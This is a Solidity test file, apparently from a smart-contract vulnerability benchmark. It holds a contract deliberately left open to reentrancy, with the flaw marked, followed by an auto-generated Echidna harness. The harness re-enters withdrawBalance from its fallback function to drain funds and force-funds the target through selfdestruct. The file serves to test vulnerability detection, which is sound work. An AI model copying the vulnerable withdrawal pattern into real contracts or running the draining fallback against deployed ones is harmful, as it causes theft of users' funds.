/*
 * @source: https://github.com/trailofbits/not-so-smart-contracts/blob/master/reentrancy/Reentrancy.sol
 * @author: -
 * @vulnerable_at_lines: 24
 */

 pragma solidity ^0.4.15;

 contract Reentrance {
     mapping (address => uint) userBalance;

     function getBalance(address u) constant returns(uint){
         return userBalance[u];
     }

     function addToBalance() payable{
         userBalance[msg.sender] += msg.value;
     }

     function withdrawBalance(){
         // send userBalance[msg.sender] ethers to msg.sender
         // if mgs.sender is a contract, it will call its fallback function
         // <yes> <report> REENTRANCY
         if( ! (msg.sender.call.value(userBalance[msg.sender])() ) ){
             throw;
         }
         userBalance[msg.sender] = 0;
     }
 }

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract EchidnaHarness {
    Reentrance public target;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        target = new Reentrance();
        target.addToBalance.value(1 ether)(); // attacker deposits 1 ETH
        deposited = 1 ether;
        // Force-fund the target contract with additional ETH
        (new ForceFund).value(4 ether)(target);
    }

    function attack() public {
        target.withdrawBalance();
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited);   // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(target).balance >= 1 ether) {
            target.withdrawBalance(); // re-enter before balance is decremented
        }
    }
}

contract ForceFund {
    constructor(Reentrance target) public payable {
        selfdestruct(target);
    }
}
